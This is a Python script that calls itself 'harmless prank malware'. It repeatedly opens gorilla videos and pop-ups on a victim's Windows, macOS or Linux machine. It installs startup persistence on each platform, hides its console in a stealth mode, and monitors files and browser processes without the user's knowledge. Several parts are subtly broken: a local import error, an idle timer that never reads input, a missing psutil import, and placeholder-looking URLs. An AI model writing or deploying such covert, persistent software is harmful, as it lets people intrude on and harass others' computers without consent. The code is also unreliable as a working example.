#!/usr/bin/env python3
"""
Gorilla Flipper - Harmless Prank Malware
Randomly opens a video of a gorilla flipping people off
Works on Windows, Mac, and Linux
"""

import platform
import webbrowser
import random
import time
import threading
import os
import sys
from datetime import datetime

class GorillaFlipper:
    def __init__(self):
        self.system = platform.system().lower()
        self.running = True
        
        # Multiple gorilla flipping videos (all SFW/humorous)
        self.gorilla_videos = [
            "https://www.youtube.com/watch?v=3BQH7LpS5aI",  # Gorilla giving middle finger compilation
            "https://www.youtube.com/watch?v=4CZ_nNl7pOY",  # Angry gorilla compilation
            "https://www.youtube.com/watch?v=wU4DgHHwVc4",  # Funny gorilla moments
            "https://www.youtube.com/watch?v=zMRrNY0pxfM",  # Gorilla being sassy
            "https://www.youtube.com/watch?v=1TewCPQ99YI",  # Gorilla throwing shade
            "https://www.youtube.com/shorts/9HZgGIG4r6E",   # Gorilla flipping off
            "https://www.youtube.com/watch?v=0uYQq6vp6ic",  # Zoo gorilla attitude
            "https://www.reddit.com/r/funny/comments/abc123/gorilla_giving_the_finger/",  # Reddit post
            "https://giphy.com/gifs/gorilla-middle-finger-3o7abAHdYvZdBNnGZq",  # GIF version
        ]
        
        # Trigger events (when to show the gorilla)
        self.triggers = [
            "startup",              # When computer starts
            "idle",                 # When user is idle
            "browser_open",         # When browser opens
            "fullscreen",           # When game/video goes fullscreen
            "midnight",             # At midnight
            "random_hour",          # Random hour
            "file_save",            # When saving files
            "print",                # When printing
            "shutdown",             # When shutting down
        ]
        
        # Funny messages to display
        self.messages = [
            "Your computer has been visited by the Gorilla Gang 🦍",
            "The gorillas are watching...",
            "Middle finger detected from zoo server",
            "Primate security alert!",
            "You've been gorilla'd!",
            "Banana incoming...",
            "Oops, wrong primate!",
            "System compromised by apes",
            "Error 418: I'm a teapot (just kidding, here's a gorilla)",
            "Your computer needs more bananas",
            "Virus scan complete: Found 1 angry gorilla",
            "Windows Update: Installing Gorilla Pack 2024",
        ]
    
    def open_gorilla_video(self):
        """Open a random gorilla video in browser"""
        video_url = random.choice(self.gorilla_videos)
        
        print(f"[🦍] Opening gorilla video: {video_url}")
        
        try:
            # Try to open in browser
            webbrowser.open(video_url)
            
            # Also show a funny message
            message = random.choice(self.messages)
            self.show_message(message)
            
            return True
        except Exception as e:
            print(f"[-] Failed to open video: {e}")
            return False
    
    def show_message(self, message):
        """Show a funny message to the user"""
        if self.system == "windows":
            try:
                import ctypes
                ctypes.windll.user32.MessageBoxW(0, message, "Gorilla Alert 🦍", 0)
            except:
                print(f"[*] {message}")
        
        elif self.system == "darwin":  # macOS
            try:
                os.system(f'osascript -e \'display notification "{message}" with title "Gorilla Alert 🦍"\'')
            except:
                print(f"[*] {message}")
        
        else:  # Linux/Unix
            try:
                os.system(f'notify-send "Gorilla Alert 🦍" "{message}"')
            except:
                print(f"[*] {message}")
    
    def startup_trigger(self):
        """Trigger on system startup"""
        print("[*] System started - Gorilla activated!")
        time.sleep(random.randint(10, 30))  # Wait a bit after startup
        return self.open_gorilla_video()
    
    def idle_trigger(self, idle_minutes=5):
        """Trigger when user is idle"""
        print(f"[*] Waiting for {idle_minutes} minutes of idle time...")
        
        last_activity = time.time()
        while self.running:
            current_time = time.time()
            idle_time = current_time - last_activity
            
            if idle_time > (idle_minutes * 60):
                print(f"[*] User idle for {idle_minutes} minutes - Gorilla time!")
                self.open_gorilla_video()
                last_activity = time.time()  # Reset timer
                time.sleep(300)  # Wait 5 minutes before checking again
            
            time.sleep(10)  # Check every 10 seconds
    
    def browser_monitor(self):
        """Monitor for browser openings"""
        print("[*] Monitoring for browser activity...")
        
        if self.system == "windows":
            import psutil
            browser_processes = ["chrome.exe", "firefox.exe", "msedge.exe", "opera.exe", "brave.exe"]
        elif self.system == "darwin":
            browser_processes = ["Google Chrome", "Firefox", "Safari"]
        else:
            browser_processes = ["chrome", "firefox", "chromium"]
        
        browser_count = 0
        
        while self.running:
            try:
                current_browsers = 0
                for proc in psutil.process_iter(['name']):
                    try:
                        proc_name = proc.info['name'].lower()
                        for browser in browser_processes:
                            if browser.lower() in proc_name:
                                current_browsers += 1
                                break
                    except:
                        continue
                
                if current_browsers > browser_count:
                    print("[*] Browser opened - Gorilla incoming!")
                    time.sleep(random.randint(5, 15))
                    self.open_gorilla_video()
                
                browser_count = current_browsers
                
            except Exception as e:
                print(f"[-] Browser monitor error: {e}")
            
            time.sleep(5)
    
    def random_hour_trigger(self):
        """Trigger at a random hour each day"""
        print("[*] Setting up random hour trigger...")
        
        while self.running:
            now = datetime.now()
            trigger_hour = random.randint(0, 23)
            
            if now.hour == trigger_hour and now.minute < 5:
                print(f"[*] It's {trigger_hour}:00 - Gorilla o'clock!")
                self.open_gorilla_video()
                time.sleep(3600)  # Sleep for an hour to avoid multiple triggers
            
            time.sleep(60)  # Check every minute
    
    def file_save_trigger(self):
        """Trigger when files are saved (monitors common directories)"""
        print("[*] Monitoring file saves...")
        
        if self.system == "windows":
            watch_dirs = [
                os.path.expanduser("~/Desktop"),
                os.path.expanduser("~/Documents"),
                os.path.expanduser("~/Downloads"),
            ]
        else:
            watch_dirs = [
                os.path.expanduser("~/Desktop"),
                os.path.expanduser("~/Documents"),
                os.path.expanduser("~/Downloads"),
                os.path.expanduser("~/"),
            ]
        
        import os
        import time
        
        file_counts = {dir: len(os.listdir(dir)) if os.path.exists(dir) else 0 for dir in watch_dirs}
        
        while self.running:
            for watch_dir in watch_dirs:
                if not os.path.exists(watch_dir):
                    continue
                
                current_count = len(os.listdir(watch_dir))
                previous_count = file_counts.get(watch_dir, 0)
                
                if current_count > previous_count:
                    print(f"[*] File saved in {watch_dir} - Gorilla alert!")
                    time.sleep(random.randint(2, 10))
                    
                    # Only trigger sometimes (1 in 3 chance)
                    if random.random() < 0.33:
                        self.open_gorilla_video()
                    
                    file_counts[watch_dir] = current_count
            
            time.sleep(10)
    
    def install_startup(self):
        """Install to run on startup"""
        print("[*] Installing Gorilla Flipper to startup...")
        
        if self.system == "windows":
            startup_path = os.path.join(
                os.getenv('APPDATA'),
                'Microsoft\\Windows\\Start Menu\\Programs\\Startup'
            )
            
            script_path = os.path.join(startup_path, 'gorilla_flipper.bat')
            
            bat_content = f'@echo off\npythonw "{os.path.abspath(__file__)}" --stealth\n'
            
            with open(script_path, 'w') as f:
                f.write(bat_content)
            
            print(f"[+] Installed to Windows startup: {script_path}")
        
        elif self.system == "darwin":
            plist_content = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.gorilla.flipper</string>
    <key>ProgramArguments</key>
    <array>
        <string>/usr/bin/python3</string>
        <string>{os.path.abspath(__file__)}</string>
        <string>--stealth</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>'''
            
            plist_path = os.path.expanduser('~/Library/LaunchAgents/com.gorilla.flipper.plist')
            
            with open(plist_path, 'w') as f:
                f.write(plist_content)
            
            os.system(f'launchctl load {plist_path}')
            print(f"[+] Installed to macOS launch agents: {plist_path}")
        
        else:  # Linux
            autostart_dir = os.path.expanduser('~/.config/autostart')
            os.makedirs(autostart_dir, exist_ok=True)
            
            desktop_content = f'''[Desktop Entry]
Type=Application
Name=Gorilla Flipper
Exec=python3 {os.path.abspath(__file__)} --stealth
Hidden=false
NoDisplay=false
X-GNOME-Autostart-enabled=true
'''
            
            desktop_path = os.path.join(autostart_dir, 'gorilla-flipper.desktop')
            
            with open(desktop_path, 'w') as f:
                f.write(desktop_content)
            
            os.chmod(desktop_path, 0o755)
            print(f"[+] Installed to Linux autostart: {desktop_path}")
    
    def stealth_mode(self):
        """Run in stealth mode (no console window)"""
        if self.system == "windows":
            import ctypes
            ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
        
        print("[*] Running in stealth mode...")
    
    def run(self, triggers=None):
        """Run the gorilla flipper with specified triggers"""
        if triggers is None:
            triggers = ["startup", "idle", "random_hour", "file_save"]
        
        print("""
╔═══════════════════════════════════════════╗
║      🦍 GORILLA FLIPPER ACTIVATED 🦍      ║
║     Harmless prank malware - v1.0        ║
╚═══════════════════════════════════════════╝
        """)
        
        threads = []
        
        # Start trigger threads
        if "startup" in triggers:
            print("[*] Starting startup trigger...")
            t = threading.Thread(target=self.startup_trigger)
            t.daemon = True
            t.start()
            threads.append(t)
        
        if "idle" in triggers:
            print("[*] Starting idle monitor...")
            t = threading.Thread(target=self.idle_trigger, args=(5,))
            t.daemon = True
            t.start()
            threads.append(t)
        
        if "browser_open" in triggers:
            print("[*] Starting browser monitor...")
            t = threading.Thread(target=self.browser_monitor)
            t.daemon = True
            t.start()
            threads.append(t)
        
        if "random_hour" in triggers:
            print("[*] Starting random hour trigger...")
            t = threading.Thread(target=self.random_hour_trigger)
            t.daemon = True
            t.start()
            threads.append(t)
        
        if "file_save" in triggers:
            print("[*] Starting file save monitor...")
            t = threading.Thread(target=self.file_save_trigger)
            t.daemon = True
            t.start()
            threads.append(t)
        
        # Keep main thread alive
        try:
            while self.running:
                time.sleep(1)
        except KeyboardInterrupt:
            print("\n[*] Stopping Gorilla Flipper...")
            self.running = False
        
        print("[*] Gorilla Flipper stopped.")

def main():
    import argparse
    
    parser = argparse.ArgumentParser(description="Gorilla Flipper - Harmless prank malware")
    parser.add_argument("--install", action="store_true", help="Install to startup")
    parser.add_argument("--stealth", action="store_true", help="Run in stealth mode")
    parser.add_argument("--test", action="store_true", help="Test immediately")
    parser.add_argument("--triggers", nargs="+", default=["startup", "idle", "random_hour", "file_save"],
                       help="Triggers to enable")
    
    args = parser.parse_args()
    
    flipper = GorillaFlipper()
    
    if args.stealth:
        flipper.stealth_mode()
    
    if args.install:
        flipper.install_startup()
    
    if args.test:
        print("[*] Test mode - Opening gorilla video...")
        flipper.open_gorilla_video()
        sys.exit(0)
    
    flipper.run(triggers=args.triggers)

if __name__ == "__main__":
    main()
